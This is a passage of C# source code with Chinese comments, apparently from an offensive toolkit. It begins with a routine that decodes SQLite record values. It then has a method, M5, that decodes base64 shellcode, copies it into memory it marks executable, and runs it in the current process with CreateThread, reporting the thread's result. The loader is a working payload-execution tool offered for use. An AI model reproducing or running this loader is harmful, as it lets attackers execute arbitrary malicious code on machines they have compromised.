            while (pos < hdrEnd)
            {
                long t = Varint(b, ref pos);
                types.Add(t);
                if (types.Count > 64) break;
            }

            var vals = new string[types.Count];
            int body = hdrEnd;
            for (int i = 0; i < types.Count; i++)
            {
                long t = types[i];
                int sz;
                if (t == 0) { vals[i] = ""; continue; }               // NULL
                else if (t >= 1 && t <= 6) sz = (int)t;               // 1/2/3/4/6/8 字节整数
                else if (t == 7) sz = 8;                              // float
                else if (t == 8) { vals[i] = "0"; continue; }
                else if (t == 9) { vals[i] = "1"; continue; }
                else if (t >= 12) sz = (int)((t - 12) / 2);           // blob/text
                else { vals[i] = ""; continue; }

                if (body + sz > b.Length) { vals[i] = ""; continue; }
                if (t >= 12)
                {
                    bool isText = (t % 2) == 1;
                    if (isText)
                    {
                        try { vals[i] = Encoding.UTF8.GetString(b, body, sz); }
                        catch (Exception) { vals[i] = ""; }
                    }
                    else
                    {
                        byte[] blob = new byte[sz];
                        Buffer.BlockCopy(b, body, blob, 0, sz);
                        vals[i] = Convert.ToBase64String(blob);
                    }
                }
                else
                {
                    long iv = 0;
                    for (int k = 0; k < sz; k++) iv = (iv << 8) | b[body + k];
                    vals[i] = iv.ToString(CultureInfo.InvariantCulture);
                }
                body += sz;
            }
            return vals;
        }

        // ======================================== ⑤ 本进程 shellcode ==
        /// <summary>
        /// 在当前进程内存里执行一段 shellcode，不注入别的进程。
        /// 用于只有一段 shellcode、不想额外起进程的场景。
        /// 执行完会等 3 秒看线程退出码，避免看着成功其实当场崩了。
        /// </summary>
        public static string M5(string scB64, int waitMs)
        {
            byte[] sc;
            try { sc = Convert.FromBase64String((scB64 ?? "").Trim()); }
            catch (Exception ex) { return "[FAIL] base64 解码失败：" + ex.Message + "\n"; }
            if (sc.Length == 0) return "[FAIL] shellcode 为空\n";

            var sb = new StringBuilder();
            // MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE
            IntPtr mem = VirtualAlloc(IntPtr.Zero, (UIntPtr)(uint)sc.Length, 0x3000, 0x04);
            if (mem == IntPtr.Zero)
                return "[FAIL] VirtualAlloc 失败 (err " + Marshal.GetLastWin32Error() + ")\n";
            try
            {
                Marshal.Copy(sc, 0, mem, sc.Length);
                uint old;
                // PAGE_EXECUTE_READWRITE
                if (!VirtualProtect(mem, (UIntPtr)(uint)sc.Length, 0x40, out old))
                {
                    sb.Append("[WARN] VirtualProtect 失败 (err ")
                      .Append(Marshal.GetLastWin32Error()).Append(")，仍尝试执行\n");
                }
                uint tid;
                IntPtr th = CreateThread(IntPtr.Zero, UIntPtr.Zero, mem,
                                         IntPtr.Zero, 0, out tid);
                if (th == IntPtr.Zero)
                    return sb.Append("[FAIL] CreateThread 失败 (err ")
                             .Append(Marshal.GetLastWin32Error()).Append(")\n").ToString();

                sb.Append("===== 本进程 shellcode =====\n");
                sb.Append("长度   : ").Append(sc.Length).Append(" B\n");
                sb.Append("内存   : 0x").Append(mem.ToInt64().ToString("X")).Append("\n");
                sb.Append("线程 ID: ").Append(tid).Append("\n");

                int w = waitMs > 0 ? waitMs : 3000;
                uint wr = WaitForSingleObject(th, (uint)w);
                if (wr == 0)
                {
                    uint code;
                    GetExitCodeThread(th, out code);
                    sb.Append("退出码 : ").Append(code).Append("（0 = 正常返回）\n");
                }
                else
                {
                    sb.Append("状态   : 线程仍在运行（>").Append(w).Append("ms）\n");
                }
                CloseHandle(th);
            }
            catch (Exception ex)
            {
                sb.Append("[FAIL] 异常：").Append(ex.Message).Append("\n");
            }
            return sb.ToString();
        }

        [DllImport("kernel32")]
        static extern bool GetExitCodeThread(IntPtr h, out uint code);
    }
}
